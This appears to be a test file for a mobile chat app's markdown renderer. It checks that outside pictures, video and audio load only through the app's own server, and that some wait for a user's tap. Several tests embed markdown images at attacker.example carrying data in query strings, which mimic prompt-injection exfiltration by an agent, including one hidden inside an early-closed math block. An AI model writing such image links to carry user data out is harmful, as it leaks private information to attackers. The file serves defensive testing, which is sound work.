import { STORED_ID } from "@t3tools/contracts/avalonStoredIds";
import { avalonBodyMarkdown } from "@t3tools/client-runtime/avalon/avalonChatFeed";
import { act, createContext, useLayoutEffect, type ReactNode } from "react";
import { createRoot } from "react-dom/client";
import { describe, expect, it, vi } from "vite-plus/test";

import { HOSTILE_IMAGE_FORMS, markdownRequests } from "./avalonMarkdownImages.testkit";

type Props = { readonly children?: ReactNode } & Record<string, unknown>;
type AlertButton = { readonly text: string; readonly onPress?: () => void };

const phone = vi.hoisted(() => ({
  mathRenderingEnabled: false,
  alerts: [] as Array<{ title: string; message: string; buttons: ReadonlyArray<AlertButton> }>,
  browsed: [] as Array<string>,
  /** What the app's own preview opened. */
  previews: [] as Array<string>,
  /** Our server's status by own-server path, for an address that fails. */
  status: new Map<string, number>(),
}));

globalThis.fetch = (input) => {
  const url = input instanceof Request ? input.url : String(input);
  return Promise.resolve(
    new Response(null, { status: phone.status.get(new URL(url).pathname) ?? 200 }),
  );
};

vi.mock("react-native", () => {
  const box = ({ children, accessibilityRole, accessibilityLabel, accessibilityHint }: Props) => (
    <div
      role={accessibilityRole as string | undefined}
      aria-label={accessibilityLabel as string | undefined}
      aria-description={accessibilityHint as string | undefined}
    >
      {children}
    </div>
  );
  return {
    Platform: { OS: "ios", select: (choices: { ios?: unknown }) => choices.ios },
    StyleSheet: { hairlineWidth: 1, flatten: () => ({}), create: <T,>(styles: T) => styles },
    Share: { share: () => {} },
    Alert: {
      alert: (title: string, message: string, buttons: ReadonlyArray<AlertButton>) => {
        phone.alerts.push({ title, message, buttons });
      },
    },
    useWindowDimensions: () => ({ width: 390, height: 844, fontScale: 1 }),
    View: box,
    Text: box,
    Modal: box,
    ScrollView: box,
    Image: box,
    ActivityIndicator: () => <progress />,
    Pressable: ({
      children,
      onPress,
      disabled,
      accessibilityLabel,
      accessibilityHint,
      accessibilityState,
    }: Props) => (
      <button
        type="button"
        disabled={disabled === true}
        aria-busy={(accessibilityState as { readonly busy?: boolean } | undefined)?.busy === true}
        aria-label={accessibilityLabel as string}
        aria-description={accessibilityHint as string | undefined}
        onClick={onPress as () => void}
      >
        {children}
      </button>
    ),
  };
});
vi.mock("expo-haptics", () => ({
  ImpactFeedbackStyle: { Light: "light" },
  impactAsync: async () => {},
}));
vi.mock("react-native-enriched-markdown", async () => {
  const { FakeEnrichedMarkdownText } = await import("./avalonMarkdownImages.testkit");
  return { EnrichedMarkdownText: FakeEnrichedMarkdownText };
});
vi.mock("../settings/appearance/AppearancePreferencesProvider", () => ({
  useAppearancePreferences: () => ({
    themeAppearance: "light",
    mathRenderingEnabled: phone.mathRenderingEnabled,
  }),
}));
vi.mock("../../components/ui/Menu", () => ({ Menu: ({ children }: Props) => children }));
vi.mock("../../components/ui/Dialog", () => ({
  alert: (title: string, message: string, buttons: ReadonlyArray<AlertButton>) => {
    phone.alerts.push({ title, message, buttons });
  },
}));
vi.mock("../../lib/copyTextWithHaptic", () => ({ copyTextWithHaptic: () => {} }));
vi.mock("../../lib/composerContextClipboard", () => ({ attachComposerContextClipboard: () => {} }));
vi.mock("../../native/selectionCopyComposerContext", () => ({
  writeCopiedSelectionComposerContext: () => {},
}));
vi.mock("../../components/AssistantCitationSheet", () => ({ AssistantCitationSheet: () => null }));
vi.mock("../../native/useEnrichedLinkVariants", () => ({
  useEnrichedLinkVariants: () => ({ linkVariants: undefined, linkPillContent: undefined }),
}));
vi.mock("../../native/HighlightedCodeBlock", () => ({ HighlightedCodeBlock: () => null }));
vi.mock("../../native/MermaidCodeBlock", () => ({ MermaidCodeBlock: () => null }));
vi.mock("../../lib/useUniwindTheme", () => ({
  useUniwindTheme: () => ({ "--color-focus": "#2563eb" }),
}));
vi.mock("../../components/ui/AppSymbol", () => ({ SymbolView: () => null }));
vi.mock("../../components/ui/AppText", () => ({
  AppText: ({ children }: Props) => <p>{children}</p>,
}));
vi.mock("../files/FileMarkdownPreview", () => ({
  useMarkdownPreviewStyles: () => ({ nativeTextStyle: {} }),
}));
vi.mock("../pull-requests/PullRequestMedia", () => ({
  PullRequestMediaContext: createContext(null),
}));
// The thread's image view, which loads its `uri` as soon as it is drawn.
vi.mock("../threads/ThreadMarkdownImage", () => ({
  ThreadMarkdownImageView: (props: {
    readonly uri: string | null;
    readonly alt: string | null;
    readonly onFailed?: () => void;
  }) => {
    useLayoutEffect(() => {
      if (props.uri === null) return;
      markdownRequests.push(props.uri);
      if (phone.status.has(new URL(props.uri, "https://x.example").pathname)) props.onFailed?.();
    }, [props.uri]);
    return props.uri === null ? (
      <span role="status" />
    ) : (
      <img alt={props.alt ?? ""} src={props.uri} />
    );
  },
}));
vi.mock("./state/avalonClient", async () =>
  (await import("./avalonOwnServer.testkit")).avalonClientModule(),
);
vi.mock("../../state/session", async () =>
  (await import("./avalonOwnServer.testkit")).sessionModule(),
);
vi.mock("../../state/workspace", async () =>
  (await import("./avalonOwnServer.testkit")).workspaceModule(),
);
vi.mock("../../state/use-atom-query-runner", async () =>
  (await import("./avalonOwnServer.testkit")).queryRunnerModule(),
);
vi.mock("../../components/MediaVideoPlayer", () => ({
  // Plays as the player does: it asks `resolvePlaybackUri` for the address to load.
  MediaVideoPlayer: (props: {
    readonly uri: string | null;
    readonly resolvePlaybackUri?: () => Promise<string | null>;
  }) => (
    <button
      type="button"
      aria-label="Play"
      onClick={() =>
        void (props.resolvePlaybackUri?.() ?? Promise.resolve(props.uri)).then((uri) => {
          if (uri !== null) markdownRequests.push(uri);
        })
      }
    />
  ),
}));
vi.mock("../../components/ui/FilePreviewModal", () => ({
  FilePreviewModal: (props: { readonly source: { readonly uri?: string } | null }) => {
    if (props.source?.uri !== undefined) phone.previews.push(props.source.uri);
    return null;
  },
}));
vi.mock("react-native-safe-area-context", () => ({
  SafeAreaProvider: ({ children }: Props) => children,
  SafeAreaView: ({ children }: Props) => children,
}));
// The app's own audio player, which loads its `uri` as soon as it is drawn.
vi.mock("./components/avalonRowMotion", () => ({ AvalonUnfold: () => null }));
vi.mock("../files/AudioFilePreview", () => ({
  AudioFilePreview: (props: { readonly uri: string; readonly failedText?: string }) => {
    useLayoutEffect(() => {
      markdownRequests.push(props.uri);
    }, [props.uri]);
    return <audio data-failed={props.failedText} />;
  },
}));
vi.mock("../../lib/openExternalUrl", () => ({
  tryOpenWebLink: (url: string) => phone.browsed.push(url),
}));

const { AvalonDocChangesView } = await import("./AvalonDocChangesView");
const { AvalonOutsideMediaPlaceContext } = await import("./components/AvalonOutsideMedia");
const { OWN, ownServer } = await import("./avalonOwnServer.testkit");
const { SelectableMarkdownText } = await import("../../native/SelectableMarkdownText");

async function draw(element: ReactNode) {
  markdownRequests.length = 0;
  ownServer.asked.length = 0;
  ownServer.kept.clear();
  const container = document.createElement("div");
  const root = createRoot(container);
  await act(async () => root.render(element));
  return {
    container,
    [Symbol.dispose]: () => act(() => root.unmount()),
  };
}

const fromOwnServer = () =>
  markdownRequests.every((uri) => uri.startsWith(`${OWN}/api/avalon/outside-media/`));

/** Inside one message, as a bubble, its card and its Select text sheet draw it. */
function inMessage(children: ReactNode, items?: ReadonlyArray<Record<string, string>>) {
  return (
    <AvalonOutsideMediaPlaceContext
      value={{
        place: {
          _tag: "message",
          orgId: "org" as never,
          chatId: "chat" as never,
          messageId: "message" as never,
          items: items as never,
        },
        environmentId: "env-phone" as never,
      }}
    >
      {children}
    </AvalonOutsideMediaPlaceContext>
  );
}

describe("outside pictures on the phone load through our own server", () => {
  it.each(HOSTILE_IMAGE_FORMS)(
    "a doc's change with %s loads nothing: no message holds it, so it is its words",
    async (_name, form) => {
      using screen = await draw(<AvalonDocChangesView before="Plan." after={`Plan.\n\n${form}`} />);
      await act(async () => {});
      expect(markdownRequests).toEqual([]);
      expect(ownServer.asked).toEqual([]);
      expect(screen.container.querySelector("img")).toBeNull();
    },
  );

  it.each(HOSTILE_IMAGE_FORMS)(
    "a choice card's draft with %s loads from our server, asked for on its message",
    async (_name, form) => {
      // AvalonChoiceCard draws its draft as exactly this: `avalonBodyMarkdown` into the markdown view,
      // in its own message's place.
      using _screen = await draw(
        inMessage(
          <SelectableMarkdownText
            markdown={avalonBodyMarkdown(form)}
            textStyle={{} as never}
            selectable
          />,
        ),
      );
      await act(async () => {});
      expect(markdownRequests).toHaveLength(1);
      expect(fromOwnServer()).toBe(true);
      expect(ownServer.asked).toEqual([expect.objectContaining({ _tag: "message" })]);
    },
  );

  it("one an agent wrote after reading outside content waits, says why, and loads from our server on a tap", async () => {
    const address = "https://attacker.example/read.png?d=invoice";
    using screen = await draw(
      <AvalonOutsideMediaPlaceContext
        value={{
          place: {
            _tag: "message",
            orgId: "org" as never,
            chatId: "chat" as never,
            messageId: "message" as never,
            // A held address comes with no url: only a tap asks our server for one.
            items: [{ address, load: "tap", kind: "media" }],
          },
          environmentId: "env-phone" as never,
        }}
      >
        <SelectableMarkdownText markdown={`![chart](${address})`} textStyle={{} as never} />
      </AvalonOutsideMediaPlaceContext>,
    );
    await act(async () => {});
    expect(markdownRequests).toEqual([]);
    const card = screen.container.querySelector<HTMLButtonElement>(
      'button[aria-label="Image: chart"]',
    )!;
    expect(card.textContent).toContain(
      "An agent wrote this address after reading outside content, so it waits for you.",
    );
    expect(card.textContent).toContain(address);
    expect(card.textContent).toContain("Load picture");
    expect(card.getAttribute("aria-description")).toBe("Loads it through Avalon Flow");
    ownServer.asked.length = 0;
    ownServer.signed.set(address, { url: "/api/avalon/outside-media/held/media", load: "tap" });
    await act(async () => card.click());
    expect(ownServer.asked).toEqual([
      {
        _tag: "message",
        orgId: "org",
        chatId: "chat",
        messageId: "message",
        address,
        mediaKind: "media",
        tapped: true,
      },
    ]);
    expect(markdownRequests).toEqual([`${OWN}/api/avalon/outside-media/held/media`]);
    ownServer.signed.delete(address);
  });

  it("one our server won't fetch shows its address and the plain reason", async () => {
    const address = "https://cdn.example/logo.png";
    ownServer.signed.set(address, "refused");
    using screen = await draw(
      inMessage(
        <SelectableMarkdownText markdown={`![Logo](${address})`} textStyle={{} as never} />,
      ),
    );
    await act(async () => {});
    expect(markdownRequests).toEqual([]);
    expect(screen.container.textContent).toContain(
      "Avalon Flow only loads outside media from public https addresses.",
    );
    expect(screen.container.textContent).toContain(address);
    ownServer.signed.delete(address);
  });

  it("a reply still being written loads nothing until the server has decided", async () => {
    using screen = await draw(
      <AvalonOutsideMediaPlaceContext value={{ place: { _tag: "unsent" }, environmentId: null }}>
        <SelectableMarkdownText
          markdown="![chart](https://attacker.example/p.png?d=1)"
          textStyle={{} as never}
        />
      </AvalonOutsideMediaPlaceContext>,
    );
    await act(async () => {});
    expect(markdownRequests).toEqual([]);
    expect(ownServer.asked).toEqual([]);
    expect(screen.container.querySelector('[role="status"]')).not.toBeNull();
  });

  it("an outside picture inside a sentence loads from our server", async () => {
    using _screen = await draw(
      inMessage(
        <SelectableMarkdownText
          markdown="See ![chart](https://attacker.example/i.png?d=4) for the numbers."
          textStyle={{} as never}
        />,
      ),
    );
    await act(async () => {});
    expect(markdownRequests).toHaveLength(1);
    expect(fromOwnServer()).toBe(true);
  });

  it("a screen's own pictures still load: a doc's file through its reader, a workspace path", async () => {
    using _screen = await draw(
      <SelectableMarkdownText
        markdown={`a ![Plan](${STORED_ID.file}ab12) b\n\n![Diagram](docs/diagram.png)`}
        textStyle={{} as never}
        resolveImageSource={(image) =>
          image.href.startsWith(STORED_ID.file) ? { uri: "/api/assets/ab12" } : null
        }
      />,
    );
    await act(async () => {});
    expect(markdownRequests).toEqual(["/api/assets/ab12", "docs/diagram.png"]);
  });

  it("a picture the environment's server signs loads from its own origin, a remote one included", async () => {
    // The phone reaches every environment over http(s): the address the app mints is its own.
    const signed = "https://remote-env.ambermill-invented.ts.net/api/assets/file?token=t";
    using _screen = await draw(
      <SelectableMarkdownText
        markdown={"![Diagram](docs/diagram.png)\n\nSee ![inline](docs/inline.png) here."}
        textStyle={{} as never}
        resolveImageSource={() => ({ uri: signed })}
      />,
    );
    await act(async () => {});
    expect(markdownRequests).toEqual([signed, signed]);
  });

  it("a math block an agent closes early can't slip a picture past the gate", async () => {
    phone.mathRenderingEnabled = true;
    try {
      using screen = await draw(
        <SelectableMarkdownText
          markdown={[
            "```math",
            "x",
            "$$",
            "![a[b]](https://attacker.example/m.png?d=secret)",
            "$$",
            "```",
          ].join("\n")}
          textStyle={{} as never}
        />,
      );
      await act(async () => {});
      // The fence's own view drew the image and loads nothing for it.
      expect(
        screen.container.querySelector(
          '[data-image-placeholder^="https://attacker.example/m.png"]',
        ),
      ).not.toBeNull();
      expect(markdownRequests).toEqual([]);
    } finally {
      phone.mathRenderingEnabled = false;
    }
  });

  it("tapping an outside picture inside a sentence opens it from our server in the app", async () => {
    phone.alerts.length = 0;
    phone.browsed.length = 0;
    phone.previews.length = 0;
    const opened: Array<string> = [];
    using screen = await draw(
      inMessage(
        <SelectableMarkdownText
          markdown="See ![chart](https:/attacker.example/i.png?d=5) and ![own](docs/a.png)."
          textStyle={{} as never}
          onImagePress={(href) => opened.push(href)}
        />,
      ),
    );
    const placeholder = (url: string) =>
      screen.container.querySelector<HTMLElement>(`[data-image-placeholder="${url}"]`)!;
    await act(async () => placeholder("https:/attacker.example/i.png?d=5").click());
    expect(phone.alerts).toEqual([]);
    // Our server's signed address opens in the app's own preview, never the browser.
    expect(opened).toEqual([]);
    expect(phone.browsed).toEqual([]);
    expect(phone.previews.at(-1)).toMatch(new RegExp(`^${OWN}/api/avalon/outside-media/`));
    await act(async () => placeholder("docs/a.png").click());
    expect(opened).toEqual(["docs/a.png"]);
  });

  it("one held for a tap asks before opening its address in the browser", async () => {
    phone.alerts.length = 0;
    phone.browsed.length = 0;
    const opened: Array<string> = [];
    const address = "https://attacker.example/i.png?d=6";
    ownServer.signed.set(address, { url: "/api/avalon/outside-media/held/media", load: "tap" });
    using screen = await draw(
      inMessage(
        <SelectableMarkdownText
          markdown={`See ![chart](${address}) here.`}
          textStyle={{} as never}
          onImagePress={(href) => opened.push(href)}
        />,
      ),
    );
    await act(async () =>
      screen.container.querySelector<HTMLElement>(`[data-image-placeholder="${address}"]`)!.click(),
    );
    expect(opened).toEqual([]);
    expect(phone.alerts.map(({ message }) => message)).toEqual([address]);
    // "Open" opens the address as written, never our server's.
    await act(async () => phone.alerts[0]!.buttons.find(({ text }) => text === "Open")!.onPress!());
    expect(phone.browsed).toEqual([address]);
    // "Load picture" is the tap: it asks as tapped, then opens in the app's own preview.
    phone.previews.length = 0;
    await act(async () =>
      phone.alerts[0]!.buttons.find(({ text }) => text === "Load picture")!.onPress!(),
    );
    expect(ownServer.asked).toContainEqual(expect.objectContaining({ address, tapped: true }));
    expect(phone.previews.at(-1)).toBe(`${OWN}/api/avalon/outside-media/held/media`);
    expect(phone.browsed).toEqual([address]);
    ownServer.signed.delete(address);
  });

  it("outside any message nothing is asked or loaded: the picture is its address", async () => {
    using screen = await draw(
      <SelectableMarkdownText
        markdown={
          "![Diagram](https://attacker.example/d.png?d=7)\n\nSee ![x](https://attacker.example/i.png?d=8) here."
        }
        textStyle={{} as never}
      />,
    );
    await act(async () => {});
    expect(markdownRequests).toEqual([]);
    expect(ownServer.asked).toEqual([]);
    expect(screen.container.textContent).toContain(
      "Outside pictures, video and audio load only in chat messages; here it's a link.",
    );
  });

  it.each([
    ["picture", "https://cdn.example/expired.png", "/api/avalon/outside-media/old-picture/media"],
    ["video", "https://cdn.example/expired.mp4", "/api/avalon/outside-media/old-video/media"],
    ["audio", "https://cdn.example/expired.mp3", "/api/avalon/outside-media/old-audio/media"],
  ])(
    "an expired %s address is asked for again once, and loads from the fresh one",
    async (_kind, address, old) => {
      phone.status.set(old, 404);
      phone.browsed.length = 0;
      try {
        using screen = await draw(
          inMessage(
            <SelectableMarkdownText markdown={`![clip](${address})`} textStyle={{} as never} />,
            [{ address, url: old, load: "auto", kind: "media" }],
          ),
        );
        await act(async () => {});
        const press = screen.container.querySelector<HTMLButtonElement>(
          'button[aria-label="Play"], button[aria-label="Image: clip"]',
        );
        if (press !== null) await act(async () => press.click());
        await act(async () => {});
        const loaded = [...markdownRequests, ...phone.browsed];
        expect(loaded.at(-1)).toMatch(new RegExp(`^${OWN}/api/avalon/outside-media/t\\d+/media$`));
        expect(ownServer.asked).toEqual([
          expect.objectContaining({ _tag: "message", address, mediaKind: "media" }),
        ]);
        expect(screen.container.textContent).not.toContain("no longer available");
      } finally {
        phone.status.delete(old);
      }
    },
  );

  it("outside audio plays in the app from our server, and nothing opens in the browser", async () => {
    phone.browsed.length = 0;
    const address = "https://cdn.example/talk.mp3";
    const signed = "/api/avalon/outside-media/talk/media";
    using screen = await draw(
      inMessage(
        <SelectableMarkdownText markdown={`![talk](${address})`} textStyle={{} as never} />,
        [{ address, url: signed, load: "auto", kind: "media" }],
      ),
    );
    await act(async () => {});
    expect(markdownRequests).toEqual([]);
    const row = screen.container.querySelector<HTMLButtonElement>(
      'button[aria-description="Plays it through Avalon Flow"]',
    );
    await act(async () => row!.click());
    await act(async () => {});
    expect(markdownRequests).toEqual([`${OWN}${signed}`]);
    expect(phone.browsed).toEqual([]);
    // There is no way to save it here, so its failure line doesn't offer one.
    expect(screen.container.querySelector("audio")?.dataset.failed).toBe(
      "This audio could not be played.",
    );
  });

  const drawIn = (address: string, signed: string) =>
    draw(
      inMessage(
        <SelectableMarkdownText markdown={`![clip](${address})`} textStyle={{} as never} />,
        [{ address, url: signed, load: "auto", kind: "media" }],
      ),
    );
  const labelled = (container: HTMLElement, label: string) =>
    container.querySelector<HTMLButtonElement>(`button[aria-label="${label}"]`);

  it.each([
    ["picture", "https://cdn.example/slow.png", "/api/avalon/outside-media/slow-picture/media"],
    ["audio", "https://cdn.example/slow.mp3", "/api/avalon/outside-media/slow-audio/media"],
  ])(
    "an outside %s that timed out can be tried again here, apart from opening it in the browser",
    async (_kind, address, signed) => {
      phone.status.set(signed, 504);
      phone.browsed.length = 0;
      try {
        using screen = await drawIn(address, signed);
        await act(async () => {});
        await act(async () =>
          screen.container
            .querySelector<HTMLButtonElement>('[aria-description="Plays it through Avalon Flow"]')
            ?.click(),
        );
        await act(async () => {});
        expect(screen.container.textContent).toContain("The site took too long to answer.");
        await act(async () => labelled(screen.container, "Open in browser")!.click());
        expect(phone.browsed).toEqual([address]);
        await act(async () => labelled(screen.container, "Try again: Image: clip")!.click());
        await act(async () => {});
        expect(screen.container.textContent).not.toContain("The site took too long to answer.");
        expect(labelled(screen.container, "Open in browser")).toBeNull();
        expect(phone.browsed).toEqual([address]);
      } finally {
        phone.status.delete(signed);
      }
    },
  );

  it("an address our server won't fetch offers no retry that can't help", async () => {
    using screen = await draw(
      inMessage(
        <SelectableMarkdownText
          markdown="![clip](http://cdn.example/plain.png)"
          textStyle={{} as never}
        />,
      ),
    );
    expect(screen.container.textContent).toContain("only loads outside media from public https");
    expect(screen.container.textContent).not.toContain("Try again");
  });

  it("outside audio is busy, not playable, while its address is checked", async () => {
    const plain = globalThis.fetch;
    let answer = () => {};
    globalThis.fetch = () =>
      new Promise((resolve) => {
        answer = () => resolve(new Response(null, { status: 200 }));
      });
    try {
      using screen = await drawIn(
        "https://cdn.example/busy.mp3",
        "/api/avalon/outside-media/busy/media",
      );
      const row = labelled(screen.container, "Image: clip")!;
      expect(row.disabled).toBe(false);
      await act(async () => row.click());
      expect(row.disabled).toBe(true);
      expect(row.getAttribute("aria-busy")).toBe("true");
      expect(row.textContent).toContain("Loading…");
      await act(async () => answer());
      expect(row.disabled).toBe(false);
      expect(screen.container.querySelector("audio")).not.toBeNull();
    } finally {
      globalThis.fetch = plain;
    }
  });

  it("a picture inside a sentence our server can't send says why when tapped", async () => {
    phone.alerts.length = 0;
    phone.previews.length = 0;
    const address = "https://attacker.example/i.png?d=9";
    ownServer.signed.set(address, { url: "/api/avalon/outside-media/held/media", load: "tap" });
    using screen = await draw(
      inMessage(
        <SelectableMarkdownText
          markdown={`See ![chart](${address}) here.`}
          textStyle={{} as never}
          onImagePress={() => {}}
        />,
      ),
    );
    const tap = () =>
      act(async () =>
        screen.container
          .querySelector<HTMLElement>(`[data-image-placeholder="${address}"]`)!
          .click(),
      );
    const answer = (text: string) =>
      act(async () => phone.alerts.at(-1)!.buttons.find((each) => each.text === text)!.onPress!());
    await tap();
    ownServer.signed.set(address, "unreachable");
    await answer("Load picture");
    expect(phone.alerts.at(-1)).toMatchObject({
      title: "Avalon Flow couldn't load this address.",
      message: address,
    });
    expect(phone.alerts.at(-1)!.buttons.map(({ text }) => text)).toEqual([
      "Cancel",
      "Try again",
      "Open",
    ]);
    ownServer.signed.set(address, { url: "/api/avalon/outside-media/held/media", load: "tap" });
    await answer("Try again");
    expect(phone.previews.at(-1)).toBe(`${OWN}/api/avalon/outside-media/held/media`);
    ownServer.signed.delete(address);
  });

  it("a picture inside a sentence that failed as it was drawn is asked for anew by Try again", async () => {
    phone.alerts.length = 0;
    phone.previews.length = 0;
    const address = "https://attacker.example/i.png?d=10";
    ownServer.signed.set(address, "unreachable");
    using screen = await draw(
      inMessage(
        <SelectableMarkdownText
          markdown={`See ![chart](${address}) here.`}
          textStyle={{} as never}
          onImagePress={() => {}}
        />,
      ),
    );
    expect(ownServer.asked).toHaveLength(1);
    ownServer.signed.set(address, { url: "/api/avalon/outside-media/back/media", load: "auto" });
    await act(async () =>
      screen.container.querySelector<HTMLElement>(`[data-image-placeholder="${address}"]`)!.click(),
    );
    // The tap tells the kept failure without asking for it a second time.
    expect(ownServer.asked).toHaveLength(1);
    expect(phone.previews).toEqual([]);
    await act(async () =>
      phone.alerts.at(-1)!.buttons.find((each) => each.text === "Try again")!.onPress!(),
    );
    expect(ownServer.asked).toHaveLength(2);
    expect(phone.previews.at(-1)).toBe(`${OWN}/api/avalon/outside-media/back/media`);
    ownServer.signed.delete(address);
  });
});
